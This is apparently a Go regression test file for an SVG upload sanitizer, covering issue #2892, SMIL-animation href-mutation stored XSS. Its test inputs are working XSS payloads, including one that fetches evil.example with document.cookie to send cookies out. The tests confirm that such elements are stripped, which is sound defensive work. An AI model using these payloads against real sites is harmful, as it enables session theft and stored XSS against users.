package uploads_test

// =============================================================================
// #2892: SMIL animation href-mutation XSS vector in SVG sanitizer.
//
// SMIL animation elements (<animate>, <set>, <animateTransform>,
// <animateMotion>) can mutate an element's href/xlink:href attribute at render
// time via their values=/to=/from=/by= attributes. Before the fix, a payload
// such as:
//
//	<a id="x" href="#safe"><set attributeName="href" to="javascript:alert(1)"/></a>
//
// would survive sanitization because the static href was safe ("safe") and the
// sanitizer did not inspect SMIL mutation attributes. The browser would
// evaluate the <set> at render time and change href to javascript:alert(1),
// producing stored XSS.
//
// Fix: strip any SMIL animation element whose attributeName targets href or
// xlink:href. Non-href SMIL animations are preserved. Additionally, neutralize
// values=/to=/from=/by= on any SMIL element that contain dangerous URI schemes.
// =============================================================================

import (
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"

	"github.com/inxpired/hexago-runtime/uploads"
)

// uploadSVGBody posts an SVG body through an opted-in image/svg+xml handler
// and returns the stored bytes and HTTP status.
func uploadSVGBody(t *testing.T, svgBody []byte) (stored string, status int) {
	t.Helper()
	st := &stubStorage{}
	h := uploads.NewHandler(st, uploads.Opts{
		AllowedContentTypes: []string{"image/svg+xml"},
	})
	ct, body := buildMultipart(t, "image", "x.svg", "image/svg+xml", svgBody)
	req := httptest.NewRequest(http.MethodPost, "/admin/uploads", body)
	req.Header.Set("Content-Type", ct)
	rec := httptest.NewRecorder()
	h.ServeHTTP(rec, req)
	if rec.Code == http.StatusOK {
		calls := st.calls()
		if len(calls) > 0 {
			return string(calls[0].body), rec.Code
		}
	}
	return "", rec.Code
}

// TestSVGSanitization_SMILSetHrefJavascript_Stripped asserts that a <set>
// element whose attributeName="href" and to="javascript:..." is stripped
// entirely from the stored SVG (#2892 reproduce-first vector).
//
// RED-before: javascript: survives in stored bytes via the <set to=> attribute.
// GREEN-after: the <set> element is absent from stored bytes.
func TestSVGSanitization_SMILSetHrefJavascript_Stripped(t *testing.T) {
	svg := []byte(`<svg xmlns="http://www.w3.org/2000/svg">` +
		`<a id="link" href="#safe"><text>click</text>` +
		`<set attributeName="href" to="javascript:alert(document.cookie)"/>` +
		`</a></svg>`)

	stored, status := uploadSVGBody(t, svg)
	if status != http.StatusOK {
		t.Fatalf("expected 200 (SVG opted in); got %d", status)
	}
	if strings.Contains(stored, "javascript:") {
		t.Errorf("SMIL <set> href-mutation: javascript: survived sanitization; stored=%s", stored)
	}
	// The enclosing <a> and <text> must be preserved — we strip the SMIL element, not the parent.
	if !strings.Contains(stored, "<text") {
		t.Errorf("SMIL strip must not remove the parent <a> or sibling <text>; stored=%s", stored)
	}
}

// TestSVGSanitization_SMILAnimateHrefJavascript_Stripped asserts that an
// <animate> element with attributeName="href" and values="javascript:..." is
// stripped entirely (#2892 animate variant).
func TestSVGSanitization_SMILAnimateHrefJavascript_Stripped(t *testing.T) {
	svg := []byte(`<svg xmlns="http://www.w3.org/2000/svg">` +
		`<a href="#safe">` +
		`<animate attributeName="href" values="javascript:fetch('//evil.example/'+document.cookie)"/>` +
		`</a></svg>`)

	stored, status := uploadSVGBody(t, svg)
	if status != http.StatusOK {
		t.Fatalf("expected 200; got %d", status)
	}
	if strings.Contains(stored, "javascript:") {
		t.Errorf("SMIL <animate> href values=: javascript: survived; stored=%s", stored)
	}
	// The <animate> element itself must be gone.
	if strings.Contains(strings.ToLower(stored), "<animate") {
		t.Errorf("SMIL <animate> attributeName=href must be stripped; stored=%s", stored)
	}
}

// TestSVGSanitization_SMILAnimateTransformHrefJavascript_Stripped asserts
// that <animateTransform attributeName="href" ...> is stripped (#2892
// animateTransform variant).
func TestSVGSanitization_SMILAnimateTransformHrefJavascript_Stripped(t *testing.T) {
	svg := []byte(`<svg xmlns="http://www.w3.org/2000/svg">` +
		`<a href="#safe">` +
		`<animateTransform attributeName="href" from="javascript:alert(1)" to="javascript:alert(2)"/>` +
		`</a></svg>`)

	stored, status := uploadSVGBody(t, svg)
	if status != http.StatusOK {
		t.Fatalf("expected 200; got %d", status)
	}
	if strings.Contains(stored, "javascript:") {
		t.Errorf("SMIL <animateTransform> href from=/to=: javascript: survived; stored=%s", stored)
	}
	if strings.Contains(strings.ToLower(stored), "<animatetransform") {
		t.Errorf("SMIL <animateTransform> attributeName=href must be stripped; stored=%s", stored)
	}
}

// TestSVGSanitization_SMILSetXlinkHrefJavascript_Stripped asserts that
// <set attributeName="xlink:href" to="javascript:..."> is stripped (#2892
// xlink:href variant — SVG 1.1 documents commonly use xlink:href).
func TestSVGSanitization_SMILSetXlinkHrefJavascript_Stripped(t *testing.T) {
	svg := []byte(`<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">` +
		`<a xlink:href="#safe">` +
		`<set attributeName="xlink:href" to="javascript:alert(1)"/>` +
		`</a></svg>`)

	stored, status := uploadSVGBody(t, svg)
	if status != http.StatusOK {
		t.Fatalf("expected 200; got %d", status)
	}
	if strings.Contains(stored, "javascript:") {
		t.Errorf("SMIL <set> xlink:href mutation: javascript: survived; stored=%s", stored)
	}
}

// TestSVGSanitization_SMILSetFromTo_DangerousValues_Neutralized asserts that
// values=/from=/to= on a non-href SMIL animation that contain dangerous URI
// schemes are neutralized (belt-and-suspenders, #2892).
func TestSVGSanitization_SMILSetFromTo_DangerousValues_Neutralized(t *testing.T) {
	// animate targeting "fill" — not href — but values= contains javascript:.
	// This is a belt-and-suspenders check: a non-href-targeting SMIL element
	// with a dangerous URI in values= is neutralized but the element is kept.
	svg := []byte(`<svg xmlns="http://www.w3.org/2000/svg">` +
		`<circle r="10">` +
		`<animate attributeName="fill" values="javascript:steal();red;blue" dur="3s"/>` +
		`</circle></svg>`)

	stored, status := uploadSVGBody(t, svg)
	if status != http.StatusOK {
		t.Fatalf("expected 200; got %d", status)
	}
	if strings.Contains(stored, "javascript:") {
		t.Errorf("SMIL non-href animate: dangerous values= survived; stored=%s", stored)
	}
}

// TestSVGSanitization_BenignSMILAnimation_Preserved asserts that a legitimate
// SMIL animation (non-href, safe values) is preserved after sanitization.
// This is the green-path assertion: the sanitizer must not strip benign
// animations that are used for accessible, non-scripted SVG motion effects.
func TestSVGSanitization_BenignSMILAnimation_Preserved(t *testing.T) {
	svg := []byte(`<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100">` +
		`<circle cx="50" cy="50" r="10" fill="red">` +
		`<animate attributeName="r" from="10" to="40" dur="2s" repeatCount="indefinite"/>` +
		`</circle></svg>`)

	stored, status := uploadSVGBody(t, svg)
	if status != http.StatusOK {
		t.Fatalf("benign SMIL animate: want 200; got %d", status)
	}
	// The <animate> element itself must survive (attributeName=r, not href).
	if !strings.Contains(strings.ToLower(stored), "animate") {
		t.Errorf("benign SMIL <animate> (attributeName=r) must NOT be stripped; stored=%s", stored)
	}
	// The circle must survive.
	if !strings.Contains(stored, "circle") {
		t.Errorf("benign <circle> lost during sanitization; stored=%s", stored)
	}
}

// TestSVGSanitization_BenignSMILSet_Preserved asserts that a <set> element
// targeting a non-href attribute (e.g. visibility) is preserved.
func TestSVGSanitization_BenignSMILSet_Preserved(t *testing.T) {
	svg := []byte(`<svg xmlns="http://www.w3.org/2000/svg">` +
		`<rect width="50" height="50" visibility="hidden">` +
		`<set attributeName="visibility" to="visible" begin="2s"/>` +
		`</rect></svg>`)

	stored, status := uploadSVGBody(t, svg)
	if status != http.StatusOK {
		t.Fatalf("benign SMIL set (attributeName=visibility): want 200; got %d", status)
	}
	// The <set> targeting visibility must survive.
	if !strings.Contains(strings.ToLower(stored), "<set") {
		t.Errorf("benign <set attributeName=visibility> must NOT be stripped; stored=%s", stored)
	}
}
